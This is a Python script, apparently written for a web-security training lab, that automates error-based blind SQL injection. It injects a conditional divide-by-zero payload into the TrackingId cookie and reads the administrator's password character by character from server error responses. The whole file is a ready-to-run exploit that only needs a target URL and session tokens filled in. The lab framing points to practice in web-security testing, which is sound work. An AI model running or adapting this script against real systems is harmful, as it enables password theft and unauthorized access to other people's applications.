import requests
import string
import sys

# CHANGE THIS: Copy the exact lab URL from your browser address bar
LAB_URL = ""

# CHANGE THIS: Use the baseline TrackingId and session tokens from your Burp request
TRACKING_ID = ""
SESSION_TOKEN = ""

# Characters to test: lowercase letters and numbers
ALPHABET = string.ascii_lowercase + string.digits
PASSWORD_LENGTH = 20

def extract_password():
    extracted_password = ""
    print("[*] Starting extraction...")

    # Loop through each character position from 1 to 20
    for i in range(1, PASSWORD_LENGTH + 1):
        found = False
        for char in ALPHABET:
            # Reconstruct the tracking cookie payload matching your lab image
            payload = f"{TRACKING_ID}'||(SELECT CASE WHEN SUBSTR(password,{i},1)='{char}' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
            
            cookies = {
                "TrackingId": payload,
                "session": SESSION_TOKEN
            }
            
            # Category parameter from your GET request line
            params = {
                "category": "Pets"
            }

            try:
                # Send the request without following redirects automatically
                response = requests.get(LAB_URL, cookies=cookies, params=params, allow_redirects=False, timeout=10)
                
                # Check for the 500 Internal Server Error triggered by TO_CHAR(1/0)
                if response.status_code == 500:
                    extracted_password += char
                    sys.stdout.write(char)
                    sys.stdout.flush()
                    found = True
                    break  # Found the character, move to the next position
            except requests.RequestException as e:
                print(f"\n[!] Connection error: {e}")
                continue
        
        if not found:
            print(f"\n[!] Failed to find character at position {i}. Check your session tokens.")
            break

    print(f"\n\n[+] Full Password Extracted: {extracted_password}")

if __name__ == "__main__":
    extract_password()